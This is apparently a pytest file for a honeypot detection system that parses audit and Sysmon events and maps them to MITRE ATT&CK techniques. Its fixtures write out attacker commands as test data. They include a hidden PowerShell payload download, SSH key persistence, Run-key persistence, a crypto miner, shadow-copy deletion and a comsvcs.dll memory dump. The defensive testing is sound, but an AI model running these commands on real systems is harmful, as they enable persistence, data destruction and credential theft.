import importlib.util
from pathlib import Path

from collector.ingest import VMStore

ROOT = Path(__file__).resolve().parent.parent
spec = importlib.util.spec_from_file_location("hp_agent", ROOT / "agent" / "hp_agent.py")
agent = importlib.util.module_from_spec(spec)
spec.loader.exec_module(agent)

LOG = """\
type=USER_AUTH msg=audit(1700000000.100:10): pid=812 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=? acct="root" exe="/usr/sbin/sshd" hostname=203.0.113.5 addr=203.0.113.5 terminal=ssh res=failed'
type=USER_LOGIN msg=audit(1700000001.000:11): pid=812 uid=0 auid=1000 ses=7 msg='op=login id=1000 exe="/usr/sbin/sshd" hostname=203.0.113.5 addr=203.0.113.5 terminal=sshd res=success'
type=SYSCALL msg=audit(1700000005.000:12): arch=c000003e syscall=59 success=yes exit=0 ppid=900 pid=901 auid=1000 uid=0 ses=7 comm="sh" exe="/usr/bin/dash" key="hp_exec"
type=EXECVE msg=audit(1700000005.000:12): argc=3 a0="sh" a1="-c" a2=6563686F206B6579203E3E202F726F6F742F2E7373682F617574686F72697A65645F6B657973
type=CWD msg=audit(1700000005.000:12): cwd="/tmp"
type=EOE msg=audit(1700000005.000:12):
type=SYSCALL msg=audit(1700000006.000:13): arch=c000003e syscall=42 success=yes exit=0 pid=902 auid=1000 uid=0 ses=7 exe="/dev/shm/.x" key="hp_net"
type=SOCKADDR msg=audit(1700000006.000:13): saddr=0200115CC000025A0000000000000000
type=EOE msg=audit(1700000006.000:13):
type=SYSCALL msg=audit(1700000007.000:14): arch=c000003e syscall=257 success=yes exit=3 pid=901 auid=1000 uid=0 ses=7 exe="/usr/bin/dash" key="hp_file"
type=CWD msg=audit(1700000007.000:14): cwd="/tmp"
type=PATH msg=audit(1700000007.000:14): item=0 name="/root/.ssh/" nametype=PARENT
type=PATH msg=audit(1700000007.000:14): item=1 name="/root/.ssh/authorized_keys" nametype=NORMAL
type=EOE msg=audit(1700000007.000:14):
"""


def events():
    g = agent.Grouper()
    out = []
    for line in LOG.splitlines():
        out += g.feed(line)
    return out


def test_agent_parses_audit_records():
    evs = events()
    kinds = [e["type"] for e in evs]
    assert kinds == ["login", "login", "exec", "net", "file"]
    assert evs[0]["ok"] is False and evs[0]["user"] == "root"
    assert evs[1]["ok"] is True and evs[1]["ses"] == "7" and evs[1]["ip"] == "203.0.113.5"
    assert evs[2]["argv"] == ["sh", "-c", "echo key >> /root/.ssh/authorized_keys"]  # argument hexadécimal décodé
    assert evs[3]["dst_ip"] == "192.0.2.90" and evs[3]["dst_port"] == 4444
    assert evs[4]["path"] == "/root/.ssh/authorized_keys"


def test_collector_links_session_and_detects_techniques(tmp_path):
    store = VMStore(tmp_path)
    store.add_sensor("vm-test", "linux")
    assert store.ingest("vm-test", events(), "10.10.0.5") == 5
    c = store.db
    sessions = c.execute("SELECT src_ip, username, service FROM sessions").fetchall()
    assert sessions == [("203.0.113.5", "1000", "vm:vm-test")]
    cmd = c.execute("SELECT command, techniques FROM commands").fetchone()
    assert "authorized_keys" in cmd[0] and "T1098.004" in cmd[1]
    techs = {r[0] for r in c.execute("SELECT technique_id FROM techniques")}
    assert {"T1110.001", "T1078", "T1098.004", "T1496", "T1068"} <= techs
    assert c.execute("SELECT COUNT(*) FROM vm_events").fetchone()[0] == 3


def test_sensor_metadata_regenerate_and_revoke(tmp_path):
    store = VMStore(tmp_path)
    t1 = store.add_sensor("vm-b", "linux", "hp-linux-01", "192.168.56.101", "clean", "Ubuntu 22.04")
    t2 = store.add_sensor("vm-b", "linux")  # régénération : nouveau jeton, métadonnées conservées
    assert not store.check_token("vm-b", t1) and store.check_token("vm-b", t2)
    row = store.db.execute("SELECT vm_name, vm_ip, snapshot FROM sensors WHERE name='vm-b'").fetchone()
    assert row == ("hp-linux-01", "192.168.56.101", "clean")
    store.revoke("vm-b")
    assert not store.check_token("vm-b", t2)


def test_dashboard_add_sensor_requires_csrf(tmp_path, monkeypatch):
    monkeypatch.setenv("HP_DASH_PASSWORD", "test-only")
    import importlib
    import dashboard.app as dash
    importlib.reload(dash)
    dash.SOURCES = {"vms": tmp_path}
    c = dash.app.test_client()
    auth = {"Authorization": "Basic " + __import__("base64").b64encode(b"analyst:test-only").decode()}
    c.set_cookie("hp_src", "vms")
    assert c.post("/sensors/add", data={"name": "vm-x"}, headers=auth).status_code == 403
    r = c.post("/sensors/add", data={"name": "vm-x", "os": "linux", "csrf": dash.csrf_token()}, headers=auth)
    assert r.status_code == 200 and b"vm-x" in r.data and r.headers["Cache-Control"] == "no-store"
    assert VMStore(tmp_path).exists("vm-x")
    r = c.post("/sensors/add", data={"name": "vm-win-01", "os": "windows", "vm_ip": "192.168.44.137", "csrf": dash.csrf_token()}, headers=auth)
    assert b"install_windows.ps1 -Collector" in r.data and b"Sysmon64.exe" in r.data
    page = c.get("/sensors", headers=auth).data.decode()
    assert "Clés de registre" in page and "192.168.44.137" in page


WIN_EVENTS = [  # tels que les produit agent/windows/hp_agent.ps1
    {"type": "login", "ts": "2026-11-16T10:00:00Z", "user": "DESKTOP\\admin", "ip": "203.0.113.9", "method": "rdp", "ok": False},
    {"type": "login", "ts": "2026-11-16T10:00:05Z", "user": "DESKTOP\\user", "ip": "203.0.113.9", "method": "rdp", "ok": True,
     "ses": "0x5a1", "linked": "0x0"},
    {"type": "login", "ts": "2026-11-16T10:00:05Z", "user": "DESKTOP\\user", "ip": "203.0.113.9", "method": "rdp", "ok": True,
     "ses": "0x5a2", "linked": "0x5a1"},  # jeton lié (UAC) : même session
    {"type": "exec", "ts": "2026-11-16T10:01:00Z", "ses": "0x5a2", "pid": 4100, "ppid": 3000, "guid": "{G1}", "pguid": "{EXPLORER}",
     "user": "DESKTOP\\user", "integrity": "Medium", "exe": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "cmdline": "powershell -nop -w hidden -c \"iwr http://192.0.2.7/x.exe -OutFile C:\\Users\\Public\\x.exe\""},
    {"type": "exec", "ts": "2026-11-16T10:01:30Z", "ses": "0x3e7", "pid": 4200, "ppid": 4100, "guid": "{G2}", "pguid": "{G1}",
     "user": "NT AUTHORITY\\SYSTEM", "integrity": "System", "exe": "C:\\Users\\Public\\x.exe", "cmdline": "C:\\Users\\Public\\x.exe --donate-level 1"},
    {"type": "net", "ts": "2026-11-16T10:01:31Z", "pid": 4200, "guid": "{G2}", "exe": "C:\\Users\\Public\\x.exe", "dst_ip": "192.0.2.80", "dst_port": 3333},
    {"type": "reg", "ts": "2026-11-16T10:01:40Z", "pid": 4200, "guid": "{G2}", "exe": "C:\\Windows\\System32\\reg.exe",
     "path": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\updater", "value": "C:\\Users\\Public\\x.exe"},
    {"type": "file", "ts": "2026-11-16T10:01:41Z", "pid": 4200, "guid": "{G2}", "exe": "C:\\Users\\Public\\x.exe", "op": "creation",
     "path": "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\x.lnk"},
    {"type": "exec", "ts": "2026-11-16T10:02:00Z", "ses": "0x3e7", "pid": 900, "ppid": 600, "guid": "{SVC}", "pguid": "{SERVICES}",
     "user": "NT AUTHORITY\\SYSTEM", "integrity": "System", "exe": "C:\\Windows\\System32\\svchost.exe", "cmdline": "svchost.exe -k netsvcs"},
]


def test_windows_sensor_links_system_child_to_attacker_session(tmp_path):
    store = VMStore(tmp_path)
    store.add_sensor("vm-win", "windows")
    assert store.ingest("vm-win", WIN_EVENTS, "192.168.44.137") == len(WIN_EVENTS)
    c = store.db
    assert c.execute("SELECT src_ip, username, client_version FROM sessions").fetchall() == [
        ("203.0.113.9", "DESKTOP\\user", "sysmon · vm-win")]  # une seule session malgré les deux LogonId
    cmds = c.execute("SELECT command FROM commands ORDER BY id").fetchall()
    assert len(cmds) == 2  # le svchost du système n'est pas attribué à l'attaquant
    techs = {r[0] for r in c.execute("SELECT technique_id FROM techniques")}
    assert {"T1110.001", "T1078", "T1059.001", "T1564.003", "T1105", "T1204.002", "T1068", "T1496", "T1547.001"} <= techs
    orphan = c.execute("SELECT session_id FROM vm_events WHERE exe LIKE '%svchost.exe'").fetchone()[0]
    assert orphan is None
    linked = c.execute("SELECT COUNT(*) FROM vm_events WHERE session_id IS NOT NULL").fetchone()[0]
    assert linked == 5  # 2 processus + réseau + registre + fichier


def test_windows_linked_logons_any_order(tmp_path):
    store = VMStore(tmp_path)
    store.add_sensor("vm-win", "windows")
    evs = [WIN_EVENTS[2], WIN_EVENTS[1]] + WIN_EVENTS[3:5]  # jeton lié reçu en premier
    store.ingest("vm-win", evs, "192.168.44.137")
    assert store.db.execute("SELECT COUNT(*) FROM sessions").fetchone()[0] == 1
    assert store.db.execute("SELECT COUNT(*) FROM commands").fetchone()[0] == 2


def test_windows_rules():
    from honeypot.mitre import classify_windows
    t = lambda cmd: {x.id for x in classify_windows(cmd)}
    assert "T1136.001" in t("net user hacker P@ssw0rd /add") and "T1087.001" not in t("net user hacker P@ssw0rd /add")
    assert "T1087.001" in t("net user")
    assert {"T1105"} <= t("certutil -urlcache -split -f http://192.0.2.7/a.exe a.exe")
    assert {"T1490"} <= t("vssadmin delete shadows /all /quiet")
    assert {"T1053.005"} <= t("schtasks /create /tn upd /tr C:\\x.exe /sc onlogon")
    assert {"T1003"} <= t("rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 624 C:\\l.dmp full")


def test_token_is_checked_and_never_stored_in_clear(tmp_path):
    store = VMStore(tmp_path)
    token = store.add_sensor("vm-a", "linux")
    assert store.check_token("vm-a", token)
    assert not store.check_token("vm-a", "mauvais")
    assert not store.check_token("inconnue", token)
    stored = store.db.execute("SELECT token_hash FROM sensors").fetchone()[0]
    assert token not in stored
